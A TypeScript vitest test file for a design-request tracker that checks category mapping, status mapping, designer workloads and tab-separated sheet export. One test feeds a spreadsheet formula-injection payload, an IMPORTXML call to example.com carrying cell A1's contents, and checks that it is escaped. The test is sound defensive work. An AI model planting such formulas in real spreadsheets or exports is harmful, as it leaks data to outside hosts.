// The queue as Tracker Proker tasks, and Tracker Designer's view of who works on what.

import { describe, expect, it } from "vitest";
import { DESIGN_STEPS, designerLoads, sheetRows } from "../shared/designers";
import { categoryForDivision, picIds, prokerStatusOf, requestTasks, summarize, type ProkerCategory } from "../shared/proker";
import type { RequestItem } from "../shared/types";

const categories: ProkerCategory[] = ["Inti", "Entre", "Risdik", "Dewas", "Eksternal", "Internal"].map((label, i) => ({ id: `cat-${i}`, label, sort: i, active: true }));
const departments = [
  { name: "Inti", aliases: [] },
  { name: "Dewan Pengawas", aliases: ["Dewas"] },
  { name: "Exconn", aliases: ["External"] },
  { name: "Ekraf", aliases: ["Entrepreneur"] },
  { name: "DCM", aliases: [] },
];

const req = (over: Partial<RequestItem> = {}): RequestItem =>
  ({
    id: "r1",
    code: "DCM-2612-001",
    title: "Poster Lomba",
    kind: "content",
    service: "design",
    format: "ig_feed",
    department: "Ekraf",
    publishDate: "2026-12-20",
    status: "in_progress",
    statusAt: "2026-12-10T03:00:00.000Z",
    submittedAt: "2026-12-05T03:00:00.000Z",
    createdAt: "2026-12-05T03:00:00.000Z",
    updatedAt: "2026-12-10T03:00:00.000Z",
    requesterId: "pj",
    picId: "",
    picName: "",
    designerId: "",
    designerName: "",
    designers: [],
    socialId: "",
    socialName: "",
    resultUrl: "",
    postUrl: "",
    designRevisions: 0,
    version: 3,
    ...over,
  }) as RequestItem;

describe("the queue in Tracker Proker", () => {
  it("files a request under its division's proker", () => {
    const of = (d: string) => categoryForDivision(d, departments, categories)?.label;
    expect(of("Inti")).toBe("Inti");
    expect(of("Dewan Pengawas")).toBe("Dewas");
    expect(of("Exconn")).toBe("Eksternal");
    expect(of("Ekraf")).toBe("Entre");
    expect(of("DCM")).toBeUndefined();
  });

  it("maps the request's step to a tracker status", () => {
    expect(prokerStatusOf("submitted", 0)).toBe("todo");
    expect(prokerStatusOf("in_progress", 0)).toBe("in_progress");
    expect(prokerStatusOf("in_progress", 1)).toBe("revisi");
    expect(prokerStatusOf("in_review", 0)).toBe("in_progress");
    expect(prokerStatusOf("ready", 0)).toBe("done");
    expect(prokerStatusOf("cancelled", 0)).toBeNull();
    // Nothing was designed for an upload-only request: it is done once posted.
    expect(prokerStatusOf("ready", 0, "upload_only")).toBe("in_progress");
    expect(prokerStatusOf("done", 0, "upload_only")).toBe("done");
  });

  it("keeps every designer of a big team as PIC", () => {
    const team = ["a", "b", "c", "d"].map((id) => ({ id, name: id.toUpperCase() }));
    const [task] = requestTasks([req({ designerId: "a", designerName: "A", designers: team })], categories, departments);
    expect(picIds(task!)).toEqual(["a", "b", "c", "d"]);
    expect(task).toMatchObject({ pic1Id: "a", pic3Id: "c", picLabel: "A, B, C, D" });
  });

  it("turns requests into read-only tasks with the designers as PICs", () => {
    const tasks = requestTasks(
      [
        req({ designerId: "a", designerName: "Desainer A", designers: [{ id: "a", name: "Desainer A" }, { id: "", name: "Tamu" }] }),
        req({ id: "r2", department: "DCM", status: "done", statusAt: "2026-12-12T03:00:00.000Z", postUrl: "https://instagram.com/p/x" }),
        req({ id: "r3", status: "rejected" }),
      ],
      categories,
      departments,
    );
    expect(tasks).toHaveLength(2);
    expect(tasks[0]).toMatchObject({ id: "req-r1", requestId: "r1", requestCode: "DCM-2612-001", categoryId: "cat-1", pic1Id: "a", pic2Id: "", picLabel: "Desainer A, Tamu", startDate: "2026-12-05", deadline: "2026-12-20", status: "in_progress", completedDate: "" });
    // No proker for DCM itself: the division's name stands in.
    expect(tasks[1]).toMatchObject({ categoryLabel: "DCM", status: "done", completedDate: "2026-12-12", evidenceUrl: "https://instagram.com/p/x" });
    const sum = summarize(tasks, categories, () => "", "2026-12-15");
    expect(sum.totals).toMatchObject({ total: 2, done: 1, in_progress: 1 });
    expect(sum.byProgram.find((p) => p.label === "DCM")?.total).toBe(1);
  });
});

describe("Tracker Designer", () => {
  const team = [
    { id: "a", name: "Desainer A", teamRoles: ["design"] },
    { id: "b", name: "Desainer B", teamRoles: ["design"] },
    { id: "c", name: "Sosmed C", teamRoles: ["social"] },
  ];

  it("shows each designer's work, busiest first, and who still needs a designer", () => {
    const { loads, unassigned } = designerLoads(
      [
        req({ id: "1", title: "Satu", publishDate: "2026-12-20", designerId: "a", designerName: "Desainer A", designers: [{ id: "a", name: "Desainer A" }, { id: "b", name: "Desainer B" }] }),
        req({ id: "2", title: "Dua", publishDate: "2026-12-14", status: "in_review", designerId: "a", designerName: "Desainer A" }),
        req({ id: "3", title: "Tiga", status: "done", designerId: "b", designerName: "Desainer B" }),
        req({ id: "4", title: "Empat" }),
        req({ id: "5", title: "Lima", status: "ready", designerId: "", designerName: "Tamu" }),
      ],
      team,
      "2026-12-15",
    );
    expect(loads.map((l) => [l.name, l.items.map((i) => [i.req.title, i.lead, i.left])])).toEqual([
      ["Desainer A", [["Dua", true, -1], ["Satu", true, 5]]],
      ["Desainer B", [["Satu", false, 5]]],
      ["Tamu", [["Lima", true, 5]]],
    ]);
    expect(loads.find((l) => l.name === "Tamu")?.hasAccount).toBe(false);
    expect(unassigned.map((r) => r.title)).toEqual(["Empat"]);
    expect(DESIGN_STEPS).toEqual(["in_progress", "in_review", "ready"]);
  });

  it("lists a free designer with no work, and copies rows in the sheet's column order", () => {
    const { loads } = designerLoads([req({ id: "1", title: "Satu\tdua", designerId: "a", designerName: "Desainer A", resultUrl: "https://drive.google.com/file/d/1x" })], team, "2026-12-15");
    expect(loads.map((l) => [l.name, l.items.length])).toEqual([
      ["Desainer A", 1],
      ["Desainer B", 0],
    ]);
    expect(sheetRows(loads)).toBe(["Desainer A", "Utama", "DCM-2612-001", "Satu dua", "Ekraf", "Feed carousel", "Sedang didesain", "2026-12-20", "https://drive.google.com/file/d/1x"].join("\t"));
  });

  it("copies a title that looks like a formula or opens a quote as plain text", () => {
    const cell = (title: string) => sheetRows(designerLoads([req({ title, designerId: "a", designerName: "Desainer A" })], team, "2026-12-15").loads).split("\t")[3];
    expect(cell('=IMPORTXML("https://example.com/?"&A1)')).toBe("'=IMPORTXML(\"https://example.com/?\"&A1)");
    for (const t of ["+1", "-1", "@SUM(A1)", '"Halo', "\t=1+1", "\u200b=1+1"]) expect(cell(t)).toMatch(/^'/);
    expect(cell("Poster = Lomba")).toBe("Poster = Lomba");
  });

  it("marks work left with someone who is no longer a DCM admin", () => {
    const { loads } = designerLoads([req({ designerId: "gone", designerName: "" })], team, "2026-12-15");
    expect(loads[0]).toMatchObject({ name: "Tanpa nama", hasAccount: false, former: true });
  });
});
